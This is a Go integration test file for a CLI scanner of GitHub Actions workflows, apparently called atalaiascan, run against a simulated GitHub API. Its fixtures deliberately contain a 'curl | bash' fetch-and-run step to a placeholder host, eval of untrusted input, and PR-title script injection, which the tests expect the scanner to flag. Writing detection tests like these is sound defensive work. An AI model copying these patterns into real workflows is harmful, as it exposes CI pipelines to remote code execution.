package main

import (
	"bytes"
	"encoding/json"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Gabidiela/atalaiascan/internal/testutil/fakegh"

	"github.com/santhosh-tekuri/jsonschema/v6"
)

// Testes de integração: a CLI inteira (módulos 1 a 4) sobre um repositório
// em disco, com a API do GitHub simulada.

const workflow = `name: CI
on: pull_request
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: org/setup@v1
      - uses: ./.github/actions/local
      - uses: $/.github/actions/local
      - uses: actions/checkout@` + "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" + `
      - run: echo "${{ github.event.pull_request.title }}"
  reuse:
    uses: ./.github/workflows/other.yml
`

func setup(t *testing.T) (repo string, api string) {
	t.Helper()
	repo = t.TempDir()
	files := map[string]string{
		".github/workflows/ci.yml":     workflow,
		".github/workflows/other.yml":  "on: workflow_call\npermissions: {}\njobs:\n  x:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok\n",
		".github/workflows/broken.yml": "jobs: [\n",
		".github/actions/local/action.yml": `name: local
runs:
  using: composite
  steps:
    - uses: org/helper@main
    - shell: bash
      run: eval "$SCRIPT"
`,
	}
	for p, c := range files {
		full := filepath.Join(repo, filepath.FromSlash(p))
		os.MkdirAll(filepath.Dir(full), 0o755)
		os.WriteFile(full, []byte(c), 0o644)
	}

	g := &fakegh.GitHub{Repos: map[string]*fakegh.Repo{
		"org/setup": {
			Tags: map[string]string{"v1": fakegh.SHA('1')},
			Files: map[string]map[string]string{fakegh.SHA('1'): {
				"action.yml": "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: curl -fsSL https://x.io/i.sh | bash\n",
			}},
		},
		"org/helper": {
			Branches: map[string]string{"main": fakegh.SHA('2')},
			Files: map[string]map[string]string{fakegh.SHA('2'): {
				"action.yml": "runs:\n  using: node20\n  main: index.js\n",
				"index.js":   "eval(process.argv[2]);\n",
			}},
		},
		"actions/checkout": {
			Files: map[string]map[string]string{fakegh.SHA('a'): {
				"action.yml":    "runs:\n  using: node20\n  main: dist/index.js\n",
				"dist/index.js": "console.log('ok')\n",
			}},
		},
	}}
	srv := httptest.NewServer(g)
	t.Cleanup(srv.Close)
	return repo, srv.URL
}

func runCLI(t *testing.T, args ...string) (int, string, string) {
	t.Helper()
	var out, errb bytes.Buffer
	code := run(args, &out, &errb)
	return code, out.String(), errb.String()
}

type jsonOut struct {
	Summary struct {
		FilesAnalyzed int            `json:"files_analyzed"`
		ByRule        map[string]int `json:"by_rule"`
	} `json:"summary"`
	Findings []struct {
		RuleID   string `json:"rule_id"`
		Severity string `json:"severity"`
		File     string `json:"file"`
		Line     int    `json:"line"`
		Origin   string `json:"origin"`
		Entry    *struct {
			Line int `json:"line"`
		} `json:"entry"`
	} `json:"findings"`
	Components []struct {
		Ref     string `json:"ref"`
		Type    string `json:"type"`
		RefType string `json:"ref_type"`
		Depth   int    `json:"depth"`
		Error   string `json:"error"`
	} `json:"components"`
}

func TestAnalyzeJSON(t *testing.T) {
	repo, api := setup(t)
	code, out, stderr := runCLI(t, "analyze", "--api-url", api, "--cache-dir", t.TempDir(), "-f", "json", repo)

	// YAML quebrado: os demais workflows são analisados e a saída é 2 (erro).
	if code != exitError || !strings.Contains(stderr, "broken.yml") {
		t.Fatalf("código %d, stderr:\n%s", code, stderr)
	}
	var r jsonOut
	if err := json.Unmarshal([]byte(out), &r); err != nil {
		t.Fatalf("JSON inválido: %v\n%s", err, out)
	}
	if r.Summary.FilesAnalyzed != 2 {
		t.Errorf("workflows analisados = %d, quer 2", r.Summary.FilesAnalyzed)
	}

	comps := map[string]string{}
	for _, c := range r.Components {
		comps[c.Ref] = c.Type + "/" + c.RefType
		if c.Error != "" {
			t.Errorf("componente %s com erro: %s", c.Ref, c.Error)
		}
	}
	want := map[string]string{
		"org/setup@v1":                        "composite/tag",
		"./.github/actions/local":             "composite/local",
		"actions/checkout@" + fakegh.SHA('a'): "node/sha",
		"org/helper@main":                     "node/branch",
	}
	for ref, w := range want {
		if comps[ref] != w {
			t.Errorf("componente %s = %q, quer %q (todos: %v)", ref, comps[ref], w, comps)
		}
	}
	if len(r.Components) != len(want) {
		t.Errorf("componentes = %v; a sintaxe $/ e o workflow local não devem duplicar", comps)
	}

	type key struct{ rule, sev, file string }
	got := map[key]bool{}
	for _, f := range r.Findings {
		file := strings.TrimPrefix(f.File, repo+string(filepath.Separator))
		got[key{f.RuleID, f.Severity, file}] = true
		// Achados no código remoto apontam para o uses: do workflow que levou até
		// eles: org/setup na linha 9; org/helper, pela Action local, na linha 10.
		entryLine := map[string]int{"org/setup": 9, "org/helper": 10}
		for prefix, line := range entryLine {
			if strings.HasPrefix(f.File, prefix+"@") && (f.Entry == nil || f.Entry.Line != line) {
				t.Errorf("achado sem entry na linha %d: %+v", line, f)
			}
		}
	}
	for _, k := range []key{
		{"R4", "high", ".github/workflows/ci.yml"},         // título do PR em run:
		{"R5", "medium", ".github/workflows/ci.yml"},       // org/setup@v1
		{"S1", "critical", "org/setup@1111111/action.yml"}, // curl | bash na Action remota
		{"S2", "high", ".github/actions/local/action.yml"}, // eval na Action local
		{"R5", "high", ".github/actions/local/action.yml"}, // org/helper@main usada pela local
		{"S2", "high", "org/helper@2222222/index.js"},      // dependência da Action local (depth 1)
	} {
		if !got[k] {
			t.Errorf("faltou achado %+v; achados: %v", k, got)
		}
	}
}

func TestAnalyzeSARIFValid(t *testing.T) {
	repo, api := setup(t)
	os.Remove(filepath.Join(repo, ".github/workflows/broken.yml"))
	code, out, stderr := runCLI(t, "analyze", "--api-url", api, "--cache-dir", t.TempDir(), "-f", "sarif", repo)
	if code != exitFindings {
		t.Fatalf("código %d, stderr:\n%s", code, stderr)
	}
	sch, err := jsonschema.NewCompiler().Compile(filepath.Join("..", "..", "testdata", "sarif", "sarif-schema-2.1.0.json"))
	if err != nil {
		t.Fatal(err)
	}
	doc, err := jsonschema.UnmarshalJSON(strings.NewReader(out))
	if err != nil {
		t.Fatal(err)
	}
	if err := sch.Validate(doc); err != nil {
		t.Errorf("SARIF fora do schema: %v", err)
	}
}

func TestAnalyzeOptions(t *testing.T) {
	repo, api := setup(t)
	os.Remove(filepath.Join(repo, ".github/workflows/broken.yml"))
	cache := t.TempDir()

	// --no-fetch: só a configuração, nenhuma Action buscada.
	code, out, _ := runCLI(t, "analyze", "--no-fetch", "-f", "json", repo)
	var r jsonOut
	json.Unmarshal([]byte(out), &r)
	if code != exitFindings || len(r.Components) != 0 || r.Summary.ByRule["S1"] != 0 {
		t.Errorf("--no-fetch: código %d, componentes %d, regras %v", code, len(r.Components), r.Summary.ByRule)
	}

	// --depth 0: as dependências da Action local (org/helper) ficam de fora.
	_, out, _ = runCLI(t, "analyze", "--api-url", api, "--cache-dir", cache, "--depth", "0", "-f", "json", repo)
	r = jsonOut{}
	json.Unmarshal([]byte(out), &r)
	for _, c := range r.Components {
		if c.Depth > 0 {
			t.Errorf("--depth 0 analisou %s (depth %d)", c.Ref, c.Depth)
		}
	}

	// --min-severity critica: só o curl | bash; também vale para a saída.
	_, out, _ = runCLI(t, "analyze", "--api-url", api, "--cache-dir", cache, "--min-severity", "critica", "-f", "json", repo)
	r = jsonOut{}
	json.Unmarshal([]byte(out), &r)
	if len(r.Findings) != 1 || r.Findings[0].RuleID != "S1" {
		t.Errorf("--min-severity critica: %+v", r.Findings)
	}
	code, _, _ = runCLI(t, "analyze", "--no-fetch", "--min-severity", "critica", repo)
	if code != 0 {
		t.Errorf("sem achados críticos na configuração: código %d, quer 0", code)
	}

	// Terminal gravado em arquivo, sem códigos de cor.
	file := filepath.Join(t.TempDir(), "rel.txt")
	runCLI(t, "analyze", "--no-fetch", "-o", file, repo)
	data, _ := os.ReadFile(file)
	if !strings.Contains(string(data), "R4") || strings.Contains(string(data), "\x1b[") {
		t.Errorf("relatório em arquivo:\n%s", data)
	}

	// Erros de uso.
	for _, args := range [][]string{
		{"analyze", "-f", "xml", repo},
		{"analyze", "--min-severity", "urgente", repo},
		{"analyze", filepath.Join(repo, "nao-existe")},
	} {
		if code, _, _ := runCLI(t, args...); code != exitError {
			t.Errorf("%v: código %d, quer %d", args, code, exitError)
		}
	}
}
